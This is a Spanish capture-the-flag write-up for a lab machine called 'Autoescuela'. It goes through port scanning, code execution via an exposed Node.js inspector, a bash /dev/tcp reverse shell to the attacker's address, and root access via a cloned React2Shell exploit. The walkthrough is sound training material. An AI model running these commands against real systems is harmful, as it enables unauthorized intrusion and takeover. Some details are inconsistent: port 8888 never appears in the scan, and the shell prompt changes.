# Autoescuela

Dificultad: Fácil

***

### Reconocimiento

Verificamos conectividad con la máquina objetivo:

```bash
ping -c 1 172.17.0.2
```

Escaneo completo de puertos:

```bash
sudo nmap -p- -sS --min-rate 1000 -vvv -n -Pn 172.17.0.2 -oG allPorts
```

Puertos abiertos:

```
PORT     STATE SERVICE    REASON
8080/tcp open  http-proxy syn-ack ttl 64
9229/tcp open  unknown    syn-ack ttl 64
```

Enumeración de versiones y servicios:

```bash
sudo nmap -p8080,9229 -sVC 172.17.0.2 -o targeted
```

Resultado relevante:

```
PORT     STATE SERVICE VERSION
8080/tcp open  http    Node.js (Express middleware)
|_http-title: Autoescuela Hackcar - Inicio
|_http-open-proxy: Proxy might be redirecting requests
9229/tcp open  unknown
```

Identificamos la tecnología web:

```bash
whatweb http://172.17.0.2:8080/
```

Salida:

```
http://172.17.0.2:8080/ [200 OK] Bootstrap, Country[RESERVED][ZZ], HTML5, IP[172.17.0.2], Script, Title[Autoescuela Hackcar - Inicio], X-Powered-By[Express]
```

Enumeramos directorios en el puerto 8080:

```bash
gobuster dir -u http://172.17.0.2:8080 -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt
```

Resultados:

```
css                  (Status: 301) [Size: 153] [--> /css/]
contacto             (Status: 200) [Size: 6400]
Carnets              (Status: 200) [Size: 7053]
```

***

### Explotación

En el puerto `8080` podemos ver la web de la autoescuela, pero no parece que haya mucho más a parte de la página principal y la sección de contacto. El formulario parece que no refleja nada en la web por lo que XSS queda descartado a priori.

Investigando, el puerto `9229` corresponde al inspector de Node.js, que parece está expuesto sin autenticación. Esto permite ejecutar código arbitrario en el contexto del proceso Node.js.

Nos conectamos al inspector:

```bash
node inspect 172.17.0.2:9229
```

Una vez dentro, ejecutamos comandos del sistema usando el módulo `child_process`:

```javascript
exec process.mainModule.require('child_process').execSync('id').toString()
```

Resultado:

```
'uid=1001(webuser) gid=1001(webuser) groups=1001(webuser)\n'
```

Confirmamos el usuario:

```javascript
exec process.mainModule.require('child_process').execSync('whoami').toString()
```

Resultado:

```
'webuser\n'
```

Lanzamos una reverse shell hacia nuestra máquina atacante (`172.17.0.1`) en el puerto `4444`:

```javascript
exec process.mainModule.require('child_process').exec('bash -c "bash -i >& /dev/tcp/172.17.0.1/4444 0>&1"')
```

En la máquina atacante, ponemos a la escucha:

```bash
nc -lvnp 4444
```

Recibimos la conexión:

```
Listening on 0.0.0.0 4444
Connection received on 172.17.0.2 34336
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
webuser@e0bfae47dd07:/root/react_app$
```

Mejoramos la shell a una TTY interactiva:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Suspensión con `Ctrl+Z`, luego:

```bash
stty raw -echo; fg
export TERM=xterm-256color
export SHELL=/bin/bash
```

Listamos el directorio actual:

```bash
ls
```

Contenido:

```
app            next.config.js  package-lock.json  tsconfig.json
next-env.d.ts  node_modules    package.json
```

Ya tenemos acceso como el usuario `webuser`.

***

### Escalada de privilegios

Una vez dentro como `webuser`, enumeramos posibles vectores de escalada:

```bash
sudo -l
id
groups
uname -a
hostname
cat /etc/os-release
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null
find / -writable -type f 2>/dev/null
```

Resultados relevantes:

* `sudo -l` pide contraseña y no hay reglas `NOPASSWD`.
* `id` muestra solo el usuario `webuser`.
* No hay binarios SUID/SGID inusuales ni capabilities explotables.
* No se encuentran archivos escribibles interesantes.

Revisamos la aplicación Next.js en `/root/react_app`. En `package.json` observamos versiones vulnerables:

```json
"react": "19.x",
"next": "15.x"
```

Investigando, estas versiones son vulnerables a **React2Shell (CVE-2025-55182)**, una vulnerabilidad de ejecución remota de comandos en Next.js.

Clonamos el exploit:

```bash
git clone https://github.com/xalgord/React2Shell.git
cd React2Shell
python -m venv venv
source venv/bin/activate
pip install requests
```

Ejecutamos el exploit contra el servicio Next.js en el puerto `8888`:

```bash
python3 react2shell.py -u http://172.17.0.2:8888/
```

Salida:

```
╔════════════════════════════════════════════════════════════╗
║              React2Shell - Next.js RCE Shell               ║
║  Target: http://172.17.0.2:8888/                           ║
║  Root Mode: OFF                                            ║
║  Type: Standalone (No Dependencies)                        ║
╚════════════════════════════════════════════════════════════╝

Commands:
  .root     - Toggle root mode (sudo -i)
  .save     - Save output to file
  .download - Download file from target
  .exit     - Exit shell
  .help     - Show this help

[*] Initializing shell...
ubuntu@target:/root/react_app$ .root
[*] Root mode ENABLED
root@target:/root$ whoami
root
root@target:/root$
```

Obtenemos una shell como `root`.
